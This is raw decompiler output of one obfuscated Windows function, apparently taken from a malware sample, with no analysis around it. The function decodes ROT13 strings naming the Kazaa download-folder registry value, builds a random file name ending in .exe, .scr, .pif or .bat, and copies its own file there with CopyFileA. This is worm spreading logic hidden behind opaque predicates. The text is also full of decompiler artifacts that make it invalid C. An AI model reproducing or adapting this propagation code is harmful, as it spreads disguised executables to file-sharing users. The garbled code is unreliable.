extern char g_4f32a0;  // "e"
extern char g_4f32a8;  // "r"
extern char g_4f32b0;  // "f"
extern char g_4f32b8;  // "t"
extern char g_4f392c;
extern char g_5001ae;
extern char g_52a171;
extern char g_539cb9;
extern char g_54645f;
extern char g_547bec;
extern char g_567bf5;
extern char g_5757ef;
extern char g_575881;

void VM_1()
{
    int <0x4e6f6e653531383136323130[is_2]|Stack bp0, 1 B>;  // [bp+0x0]
    int tmp_247;  // tmp #247
    int tmp_823;  // tmp #823
    int tmp_538;  // tmp #538
    int tmp_14;  // tmp #14
    int tmp_309;  // tmp #309
    int tmp_1061;  // tmp #1061
    unsigned int v0;  // [bp-0x1a8]
    int tmp_805;  // tmp #805
    int tmp_749;  // tmp #749
    unsigned int v1;  // [bp-0x1a4]
    unsigned int v2;  // [bp-0x1a0]
    char *v3;  // [bp-0x198], Other Possible Types: unsigned int
    unsigned int v4;  // [bp-0x190]
    unsigned int v5;  // [bp-0x18c], Other Possible Types: char *
    unsigned int v6;  // [bp-0x188]
    unsigned int v7;  // [bp-0x186]
    unsigned int v8;  // [bp-0x184], Other Possible Types: unsigned short, char *
    unsigned short v9;  // [bp-0x182]
    unsigned short v10;  // [bp-0x180]
    unsigned short v11;  // [bp-0x17e]
    char *v12;  // [bp-0x174]
    char v13;  // [bp-0x170]
    unsigned int v14;  // [bp-0x16c]
    char v15;  // [bp-0x168]
    char v16;  // [bp-0x129]
    char v17;  // [bp-0x128]
    char v18;  // [bp-0x28]
    unsigned int v19;  // [bp-0x8]
    unsigned int v20;  // [bp-0x4]
    unsigned int v21;  // [bp+0x0]
    unsigned int v22;  // [bp+0x4]
    unsigned int v23;  // [bp+0xc]
    unsigned int v24;  // [bp+0x10]
    unsigned int v25;  // [bp+0x14]
    unsigned int v26;  // [bp+0x1c]
    unsigned int v27;  // [bp+0x20]
    unsigned int v28;  // [bp+0x24]
    unsigned int v29;  // [bp+0x28]
    unsigned int v30;  // [bp+0x2c]
    unsigned int v31;  // [bp+0x30]
    unsigned int v32;  // [bp+0x34]
    char *v33;  // [bp+0x38]
    unsigned int v34;  // [bp+0x3c]
    char *v35;  // ecx
    char *v36;  // eax
    unsigned int v37;  // eax
    unsigned int v38;  // eax
    char *v39;  // eax
    unsigned short v40;  // dx
    char *v42;  // eax
    unsigned int v43;  // id
    unsigned int v44;  // ac
    char *v45;  // eax
    unsigned int v46;  // d
    char *v47;  // eax
    unsigned int v48;  // eax
    unsigned int v49;  // eax
    unsigned int v50;  // eax

    v20 = &<0x4e6f6e653531383136323130[is_2]|Stack bp0, 1 B>;
    v19 = 3141592654 ^ &v20;
    v12 = v35;
    v14 = 0x100;
    v36 = GetTickCount();
    srand(v36);
    memset(&v15, NULL, 0x40);
    memset(&v18, NULL, 0x20);
    CiphStr(&v15, "Fbsgjner\\Xnmnn\\Genafsre");
    CiphStr(&v18, "QyQve0");
    memset(&v17, NULL, 0x100);
    v37 = RegOpenKeyExA(0x80000001, &v15, 0, 1, &v13);
    if (!v37)
    {
        v38 = RegQueryValueExA(*((int *)&v13), &v18, NULL, NULL, &v17, &v14);
        if (!v38)
        {
            RegCloseKey(*((int *)&v13));
            v11 = 11 CONCAT 106 | ~(v17);
            *((unsigned short *)&v38) = (char)v11;
            tmp_247 = (~((char)v38 | (char)v11) ? &g_575881 : &g_5757ef) - 4;
            tmp_823 = (__ROR__(*((int *)tmp_247) ^ (~((char)v38 | (char)v11) ? 4741249 : 4741103) ^ 519463149, 1) ^ 397770388) + 395587441;
            if ((tmp_823 * 0x1000000 | tmp_823 * 0x100 & 0xff0000 | tmp_823 >> 8 & 0xff00 | tmp_823 >> 24 & 255) == 57139)
            {
                v39 = strlen(&v17);
                *((char *)&v10) = 126 CONCAT 74 | ~(*((char *)(&v16 + v39)));
                v40 = (char)v10;
                v11 = (char)v10;
                tmp_538 = ~((char)v11 & (char)v11);
                v4 = -2070 & ([D] x86g_calculate_eflags_all(0xd<32>, t538, 0x0<32>, 0x0<32>) | 514 | 0x200000) | 2069 & ([D] x86g_calculate_eflags_all(0x1<32>, Conv(8->32, dl<1>), 0x2f<32>, 0x0<32>) | 514 | 0x200000);
                if ((!(char)tmp_538 ? (int *)((char *)&g_52a171 + __ROL__(__ROL__(-238615046, 3) - 238383958, 1)) : (int *)((char *)&g_52a171 + __ROL__(__ROL__(29813779, 3) - 238383958, 1))) != 5667829)
                {
                    v42 = strlen(&v17);
                    *((char *)(&v16 + v42)) = 92;
                    v4 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | 0x200000;
                }
                v3 = v4;
                v46 = (v3 >> 10 == 1 ? -1 : 1);
                v43 = v3 >> 21 & 1;
                v44 = v3 >> 18 & 1;
                v45 = strlen(&v17);
                tmp_14 = v45;
                v8 = ~(*((char *)(&v16 + v45)));
                v9 = (char)v8;
                tmp_247 = [D] x86g_calculate_eflags_all(0x1<32>, Conv(8->32, Load(addr=stack_base-388, size=1, endness=Iend_LE)), 0x5c<32>, 0x0<32>) | 514 | v46 & 0x400 | v43 * 0x200000 & 0x200000 | v44 * 0x40000 & 0x40000;
                v8 = (char)v9;
                *((unsigned short *)&v45) = (char)v8;
                tmp_309 = ~((char)v45 | (char)v9);
                v4 = -2070 & ([D] x86g_calculate_eflags_all(0xd<32>, t309, 0x0<32>, 0x0<32>) | 514 | v46 & 0x400 | v43 * 0x200000 & 0x200000 | v44 * 0x40000 & 0x40000) | 2069 & tmp_247;
                v3 = tmp_14;
                tmp_1061 = ((char)tmp_309 ? 17187851 : 17064625);
                if ((((tmp_1061 * 0x1000000 | tmp_1061 * 0x100 & 0xff0000 | tmp_1061 >> 8 & 0xff00 | 1) - 1) * 0x100 & 0xff0000 | (tmp_1061 * 0x1000000 | tmp_1061 * 0x100 & 0xff0000 | tmp_1061 >> 8 & 0xff00 | 1) - 1 >> 8 & 0xff00 | (tmp_1061 * 0x1000000 | tmp_1061 * 0x100 & 0xff0000 | tmp_1061 >> 8 & 0xff00 | 1) - 1 >> 24 & 255) != 287409)
                {
                    v2 = v4;
                    v46 = (v2 >> 10 == 1 ? -1 : 1);
                    v43 = v2 >> 21 & 1;
                    v44 = v2 >> 18 & 1;
                    v47 = strcat(&v17, "\\");
                    v4 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v46 & 0x400 | (v2 >> 21 & 1) * 0x200000 & 0x200000 | (v2 >> 18 & 1) * 0x40000 & 0x40000;
                    v3 = v47;
                }
                v25 = 0xf0000;
                v28 = &v20;
                v21 = "QyQve0";
                v31 = &v17;
                v30 = &g_4f3294;
                v33 = v3;
                v23 = strlen;
                v24 = v4;
                v34 = strcat;
                v27 = "QyQve0";
                v26 = 138783;
                v20 = 514 | v46 & 0x400 | v43 * 0x200000 & 0x200000 | v44 * 0x40000 & 0x40000;
                v22 = 514 | v46 & 0x400 | v43 * 0x200000 & 0x200000 | v44 * 0x40000 & 0x40000;
                v29 = rand;
                v20 = 514 | v46 & 0x400 | v43 * 0x200000 & 0x200000 | v44 * 0x40000 & 0x40000;
                v32 = 514 | v46 & 0x400 | v43 * 0x200000 & 0x200000 | v44 * 0x40000 & 0x40000;
                v48 = rand();
                v5 = v48 & 2147483655;
                if ((v48 & 2147483655) < 0)
                {
                    v8 = (v5 - 1 | ~(7)) + 1;
                    v5 = v8;
                }
                v7 = v5;
                v8 = (&g_4f392c)[v7];
                v49 = strlen(&v17);
                strcpy(&(&v17)[v49], v8);
                strcat(&v17, ".");
                v50 = rand();
                v0 = (~(v50 >> 31) + 1 CONCAT v50) /m 6 >> 32;
                if (!(int)((~(v50 >> 31) + 1 CONCAT v50) /m 6 >> 32))
                {
LABEL_353235303537353534373839303630:
                    strcat(&v17, "ex");
                    v5 = &g_4f32a0;
                }
                else
                {
                    v8 = ~(v0) + 1;
                    v6 = v8;
                    tmp_805 = v8;
                    v8 = ~(v6 & v8);
                    v0 = v8;
                    if (!~(v6 & tmp_805))
                        goto LABEL_353235303537353534373839303630;
                    v8 = ~(~(v0) + 1);
                    v1 = v8;
                    if (v0 != 1)
                    {
                        v8 = ~(v1) + 1;
                        v6 = v8;
                        tmp_749 = v8;
                        v8 = ~(v6 & v8);
                        v1 = v8;
                        if (~(v6 & tmp_749))
                        {
                            if (v1 != 1)
                            {
                                strcat(&v17, "ba");
                                v5 = &g_4f32b8;
                                goto LABEL_353337303939323534313532363130;
                            }
                            else
                            {
                                strcat(&v17, "pi");
                                v5 = &g_4f32b0;
                                goto LABEL_353337303939323534313532363130;
                            }
                        }
                    }
                    strcat(&v17, "sc");
                    v5 = &g_4f32a8;
LABEL_353337303939323534313532363130:
                }
                strcat(&v17, v5);
                CopyFileA(v12, &v17, 1);
            }
        }
    }
    return;
}
